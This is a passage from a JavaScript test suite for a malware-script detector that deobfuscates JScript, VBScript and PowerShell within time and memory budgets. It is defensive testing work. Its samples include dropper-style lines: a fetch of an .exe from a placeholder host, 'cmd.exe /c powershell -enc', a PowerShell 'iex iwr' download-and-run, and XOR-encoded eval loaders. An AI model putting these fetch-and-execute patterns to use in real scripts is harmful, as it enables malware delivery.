    'var z = [1]; z.push(z); var l = z + "";',
    'function m() { return arguments.length + ""; } var n = m(1, 2, 3);',
  ].join('\n'));
  for (const want of ["a = '  x'", "b = 'x  '", "c = '5960'", "d = 'a[-$]b[-$]c'", "e = 'acac'", "f = 'a<1>b<2>'", "g = 'a+b'", "h = '9'", "i = 'Hi'", "j = '1234'", "k = '1xyz4'", "l = '1,'", "n = '3'"]) {
    assert.ok(t.includes(want), want + ' in ' + t);
  }
});

test('VBScript built-ins rewritten for bounds keep their results', () => {
  const run = (src) => L.VbsEval.run([src], SE.makeBudget())[0].text;
  const t = run([
    'a = Trim("  x  ") & "|" & LTrim("  x  ") & "|" & RTrim("  x  ")',
    'b = CStr(InStrRev("' + 'ab'.repeat(3000) + 'c", "' + 'ab'.repeat(20) + '"))',
    'c = CStr(CDbl("12") + CDbl(" 1.5e1 ") + CDbl("&H10"))',
    'Sub Fill(arr)',
    '  arr(0) = "filled"',
    'End Sub',
    'Dim d(2)',
    'Fill d',
    'e = d(0)',
  ].join('\n'));
  for (const want of ['a = "x|x  |  x"', 'b = "5961"', 'c = "43"', 'e = "filled"']) {
    assert.ok(t.includes(want), want + ' in ' + t);
  }
});

test('the budget is per file: one scan shares it across both evaluators and every layer', async () => {
  const d = new Det();
  const src = 'Do\n    s = Chr(65)\nLoop\n';
  const t0 = Date.now();
  await d.scan(src, new TextEncoder().encode(src), { fileType: '', formatTag: 'vbs' });
  assert.ok(Date.now() - t0 < LIMIT_MS);
  const b = d._finderBudget && d._finderBudget.scriptEval;
  assert.ok(b && b.spent, 'the endless loop spent the file\'s budget');
});

// ── Letting the evaluator run, and finish ───────────────────────────────────

const { JS: HOSTILE_JS_GATE } = require('../helpers/hostile-scripts.js');

for (const [name, { tag, src: make }] of Object.entries(HOSTILE_JS_GATE)) {
  test('hostile JavaScript, bounded: ' + name, () => {
    const src = make();
    const d = new Det();
    const b = SE.makeBudget();
    d._ownScriptEvalBudget = b;
    const t0 = Date.now();
    const c = d._findJScriptObfuscationCandidates(src, { formatTag: tag });
    const ms = Date.now() - t0;
    assert.ok(ms < b.ms + 3000, name + ' took ' + ms + ' ms');
    assert.ok(b.mem <= b.maxMem, name + ' held ' + b.mem + ' bytes');
    for (const x of c) assert.ok(x.deobfuscated.length <= 2 * 1024 * 1024 + 4 * src.length, 'output bounded');
  });
}

// (`opts`: the budget's; a test of what the step count decides gives it
// time enough that a slow machine's clock does not decide first.)
const jsWith = (text, tag, opts) => {
  const d = new Det();
  const b = SE.makeBudget(opts);
  d._ownScriptEvalBudget = b;
  return { c: d._findJScriptObfuscationCandidates(text, { formatTag: tag, keepAll: true }), b, d };
};
const resolvedOf = (c) => (c[0] ? c[0].resolved.map(r => (typeof r === 'string' ? r : r.v)) : []);
// Is `v` one of the strings resolved (the whole string, not a part)?
const resolvedHas = (c, v) => resolvedOf(c).some(x => x === v);
const allLayerText = (c) => { const out = []; const w = (ls) => { for (const l of ls || []) { out.push(l.text || l.code); w(l.layers); } }; for (const x of c) w(x.layers); return out.join('\n'); };

test('gate: a WSH dropper the sniff tagged bash, VBScript or plain text is evaluated', () => {
  const src = 'var u = "ht" + "tp://dl.example" + ".invalid/a.exe";\nvar x = new ActiveXObject("MSXML2.XMLHTTP");\nx.open("GET", u, false);\n';
  for (const tag of ['bash', 'vbs', 'plaintext', 'ruby']) {
    const { c } = jsWith(src, tag);
    assert.ok(resolvedHas(c, 'http://dl.example.invalid/a.exe'), tag + ': ' + JSON.stringify(resolvedOf(c)));
  }
});

test('gate: text that does not read as JavaScript is not evaluated', () => {
  const cases = [
    ['ps1', "$a = 'po' + 'wer' + 'shell'\nWrite-Host $a -ForegroundColor Red\nforeach ($i in 1..3) { Start-Sleep 1 }\n"],
    ['py', "import os\nfrom sys import argv\ndef f(x):\n    return 'a' + 'b'\nprint(f(1))\n"],
    ['plaintext', '{ "name": "x", "version": "1.0.0", "scripts": { "a": "b" } }'],
    ['plaintext', '[1, 2, 3, "a" + "b"]'.replace(' + "b"', '')],
    ['vbs', 'Dim s\ns = "po" & "wershell"\nSet o = CreateObject("WScript.Shell")\no.Run s\n'],
  ];
  for (const [tag, src] of cases) assert.equal(jsWith(src, tag).c.length, 0, tag + ': ' + src.slice(0, 40));
});

test('gate: a module that the parser reads in part still counts as JavaScript', () => {
  const src = "import fs from 'fs';\nimport { join } from 'path';\nexport default function f() {}\nvar h = 'ht' + 'tp://' + 'mod.example.invalid/x';\n";
  const { c } = jsWith(src, 'plaintext');
  assert.ok(resolvedHas(c, 'http://mod.example.invalid/x'), JSON.stringify(resolvedOf(c)));
  assert.equal(c[0].counts.dropped, 3);
  assert.ok(c[0].counts.droppedWhy.some(([w]) => w === 'import'), JSON.stringify(c[0].counts.droppedWhy));
});

test('size: code is counted, not the literals or the comments it carries', () => {
  const z = SE.codeSize('var s = "' + 'A'.repeat(100000) + '"; /* ' + 'x'.repeat(50000) + ' */ eval(s); // tail\n', 'js');
  assert.ok(z.code < 40 && z.literal === 100000 && z.longest === 100000, JSON.stringify(z));
  // A regular expression with slashes and quotes is code, not a comment
  // or a string; a template's ${…} is code again.
  const r = SE.codeSize('a = /\\/\\/"[\'/]x/g; b = 1 / 2 / 3; c = `t${ d + "q" }u`; e = f;', 'js');
  assert.equal(r.literal, 3, JSON.stringify(r));
  assert.ok(r.code > 45, JSON.stringify(r));
  // A dropper padded with a megabyte of comments runs on the whole budget.
  const pad = '/*' + ' pad'.repeat(300000) + '*/\nvar u = "ht" + "tp://pad.example" + ".invalid/p";\nWScript.Echo(u);\n';
  const { c, b } = jsWith(pad, 'js');
  assert.ok(resolvedHas(c, 'http://pad.example.invalid/p'));
  assert.equal(b.maxSteps, SE.makeBudget().maxSteps, 'not a quarter');
  // PowerShell and VBScript: their own quotes and comments.
  assert.equal(SE.codeSize("$a = 'it''s' # c\n<# block #>\n@'\nhere\n'@\n", 'ps').literal, 5 + 10);
  assert.equal(SE.codeSize('a = "x""y" \' comment\n', 'vbs').literal, 4);
});

test('loops: a download-polling loop ends, and what follows its unknown branch is read', () => {
  const src = [
    'var x = new ActiveXObject("MSXML2.XMLHTTP"); var st = 1;',
    'for (; st;) { try {',
    '  if (st == 1) { x.open("GET", "http://poll.example.invalid/a", false); x.send(); st = 2; }',
    '  WScript.Sleep(120);',
    '  if (x.readyState < 4) { continue; }',
    '  st = 0;',
    '  var cmd = "cm" + "d.exe /c " + "po" + "wershell -enc AAAA";',
    '} catch (e) {} }',
  ].join('\n');
  const { c, b } = jsWith(src, 'js');
  assert.equal(c[0].stopped, null);
  assert.ok(b.steps < 200000, 'steps ' + b.steps);
  assert.ok(resolvedHas(c, 'cmd.exe /c powershell -enc AAAA'), JSON.stringify(resolvedOf(c)));
  assert.ok(c[0].counts.notModeled.some(([n]) => n === 'host:wscript.Sleep'));
  // (In the host model's evaluation, the second, Sleep is modelled: no
  // time passes, nothing is counted.)
  assert.ok(!c[0].model.counts.notModeled.some(([n]) => n === 'host:wscript.Sleep'));
});

test('loops: a fixed loop whose only way out is a return on an unknown ends', () => {
  const src = 'function up(d) { for (;;) { var p = path.dirname(d); if (p === d) return null; d = p; } }\nvar r = up("/a/b"); var k = "ev" + "al";';
  const { c, b } = jsWith(src, 'js');
  assert.equal(c[0].stopped, null);
  assert.ok(b.steps < 100000, 'steps ' + b.steps);
  assert.equal(c[0].counts.loopsCut, 0);
});

test('loops: a loop cut short leaves what it wrote unknown, not half-built', () => {
  // A string, an array a function fills through its closure, an object.
  const src = [
    'var s = "", a = [], o = { k: "" }; function add() { a.push("b"); }',
    'eval("1");',
    'for (;;) { s += "a"; add(); o.k = o.k + "c"; }',
    'eval(s); eval(a.join("")); eval(o.k); var after = "af" + "ter";',
  ].join('\n');
  const { c } = jsWith(src, 'js', { ms: 20000 });
  assert.equal(c[0].counts.loopsCut, 1);
  assert.equal(c[0].stopped, null, 'the script goes on after the loop');
  const layers = allLayerText(c);
  assert.ok(!/aaa|bbb|ccc/.test(layers), 'no half-built value is run: ' + layers.slice(0, 80));
  assert.ok(resolvedHas(c, 'after'));
});

test('loops: the code a busy loop stands in front of is still read', () => {
  const src = 'var t = 0; while (true) { t++; if (t == 300000000) { eval("var u = \\"ht\\" + \\"tp://busy.example.invalid/x\\""); } }';
  const { c } = jsWith(src, 'js');
  assert.equal(c[0].counts.loopsCut, 1);
  assert.match(allLayerText(c), /busy\.example\.invalid/);
});

test('loops: a switch on an unknown value does not end the list around it', () => {
  const src = 'switch (WScript.Arguments.length) { case 1: x = 1; break; default: x = 2; }\nvar tail = "ta" + "il-" + "read";';
  const { c } = jsWith(src, 'js');
  assert.ok(resolvedHas(c, 'tail-read'), JSON.stringify(resolvedOf(c)));
});

test('loops: a long string read in a decoder loop is not charged on every pass', () => {
  const key = 'k3y';
  const plain = 'var u = "http://xor.example.invalid/' + 'p'.repeat(10000) + '";';
  let hex = '';
  for (let i = 0; i < plain.length; i++) hex += (plain.charCodeAt(i) ^ key.charCodeAt(i % key.length)).toString(16).padStart(2, '0');
  const src = 'var h = "' + hex + '", k = "' + key + '", o = "";\nfor (var i = 0; i < h.length; i += 2) o += String.fromCharCode(parseInt(h.substr(i, 2), 16) ^ k.charCodeAt((i / 2) % k.length));\neval(o);';
  const { c, b } = jsWith(src, 'js');
  assert.equal(c[0].stopped, null);
  assert.ok(b.steps < 2000000, 'steps ' + b.steps);
  assert.match(allLayerText(c), /xor\.example\.invalid/);
});

test('parser: a statement failing where the one before it failed is skipped to there', () => {
  // A list whose opening line was cut off: each of its lines starts a
  // statement that reads to its close and fails there.
  const src = "'x',\n".repeat(20000) + '];\nvar u = "ok" + "!";';
  const b = SE.makeBudget();
  const t0 = Date.now();
  const p = L.JsEval.parseProgram(src, b);
  assert.ok(Date.now() - t0 < 1000, 'took ' + (Date.now() - t0) + ' ms');
  assert.ok(b.steps < 500000, 'steps ' + b.steps);
  assert.ok(p.drops.n >= 1 && p.drops.n < 20, 'dropped ' + p.drops.n);
  assert.ok(p.body.some(st => st.k === 'var' && st.decls[0].name === 'u'), 'the statement after it is read');
});

test('notes: a stop in a WSH script says so; one in a library is quiet', async () => {
  const wsh = 'var sh = WScript.CreateObject("WScript.Shell"); eval("1"); var a = []; for (var i = 0; i < 5000; i++) a.push([]); for (;;) { for (var j = 0; j < 5000; j++) a[j].push(1); }';
  const lib = 'var cache = []; for (var i = 0; i < 5000; i++) cache.push([]); eval("1"); for (;;) { for (var j = 0; j < 5000; j++) cache[j].push(1); }';
  const notes = async (src) => (await scan(src, 'js')).filter(f => f && f._incomplete).map(f => f._incomplete.what);
  const n1 = await notes(wsh);
  assert.equal(n1.length, 1, JSON.stringify(n1));
  assert.match(n1[0], /JScript evaluation stopped before the end/);
  assert.equal((await notes(lib)).length, 0);
  // A size skip of a WSH script says so too.
  const big = 'WScript.Echo(1);\n' + 'x = 1;\n'.repeat(260000);
  const n2 = await notes(big);
  assert.equal(n2.length, 1, JSON.stringify(n2));
  assert.match(n2[0], /skipped this script/);
});

test('notes: an error out of an evaluator is said, whatever the script looks like', async () => {
  const notes = async (src, tag) => (await scan(src, tag)).filter(f => f && f._incomplete).map(f => f._incomplete.what);
  for (const [E, src, tag, re] of [
    [L.PsEval, '$a = "x" + "y"\n$b = $a', 'ps1', /PowerShell evaluation failed on this script/],
    [L.JsEval, 'var a = "x" + "y"; var b = a;', 'js', /JScript evaluation failed on this script/],
    [L.VbsEval, 'a = "x" & "y"\nb = a', 'vbs', /VBScript evaluation failed on this script/],
  ]) {
    const run = E.run;
    E.run = () => { throw new TypeError('injected'); };
    try {
      const n = await notes(src, tag);
      assert.ok(n.some(w => re.test(w)), JSON.stringify(n));
    } finally { E.run = run; }
  }
});

test('counts: dropped statements and calls not followed are on the candidate', () => {
  const src = 'class A {}\nconst { x } = require("os");\nvar h = require("os").hostname();\nWScript.Sleep(1); "abc".search(/b/);\nvar s = "a" + "b";';
  const { c } = jsWith(src, 'js');
  const k = c[0].counts;
  assert.equal(k.dropped, 2);
  assert.ok(k.droppedTokens > 0 && k.tokens > k.droppedTokens);
  const names = new Map(k.notModeled);
  for (const n of ['require', 'require().hostname', 'host:wscript.Sleep', 'String#search']) assert.ok(names.has(n), n + ' in ' + JSON.stringify(k.notModeled));
});

test('parser: a label at the end of the text (a URL\'s scheme on its own) is not an error', () => {
  for (const src of ['see https:', 'x = 1; a:', 'a: b: c:', 'https://example.invalid/path\nfoo:']) {
    const p = L.JsEval.parseProgram(src, SE.makeBudget());
    assert.ok(p && Array.isArray(p.body), src);
    assert.doesNotThrow(() => jsWith(src + '\n'.repeat(20), 'plaintext'));
  }
});

test('loops: a function whose loop was cut short returns an unknown value, not undefined', () => {
  const src = 'var g = false; function f() { for (;;) { if (g) return "x"; } } eval("1"); var r = f() + "-tail"; var q = "q" + "q";';
  const { c } = jsWith(src, 'js');
  assert.equal(c[0].counts.loopsCut, 1);
  assert.ok(!resolvedHas(c, 'undefined-tail'), JSON.stringify(resolvedOf(c)));
  assert.ok(resolvedHas(c, 'qq'));
});

test('loops: a return inside a function called from a fixed loop does not end the loop', () => {
  // The loop ends by its own break; the unknown return is the callee's.
  const src = 'function h(v) { if (WScript.Arguments.length) return 0; return v; }\nvar i = 0, s = ""; for (;;) { i++; h(i); s += "ab"; if (i >= 3) break; }\nvar out = s + "!";';
  const { c } = jsWith(src, 'js');
  assert.ok(resolvedHas(c, 'ababab!'), JSON.stringify(resolvedOf(c)));
});

test('gate: text too dense to read as JavaScript leaves the file\'s budget to its own language', async () => {
  // Plain-text PowerShell whose JavaScript reading runs out of memory (a
  // token a character); the PowerShell evaluator still reads it.
  // (A comment naming `eval(` gives it JavaScript's large-script shape;
  // the dense part is a comment to PowerShell.)
  const src = '$u = "ht" + "tp://dense.example" + ".invalid/a"\niex ("iwr " + $u)\n# eval(x) is not used here\n# ' + '1,'.repeat(450000) + '1\n';
  const d = new Det();
  const f = await d.scan(src, new TextEncoder().encode(src), { fileType: '', formatTag: 'plaintext' });
  const b = d._finderBudget.scriptEval;
  assert.ok(b.mem <= b.maxMem && b.kind !== 'memory', 'memory given back: ' + b.mem + ' ' + b.kind);
  const texts = layerTexts(f).join('\n');
  assert.match(texts, /dense\.example\.invalid/);
});
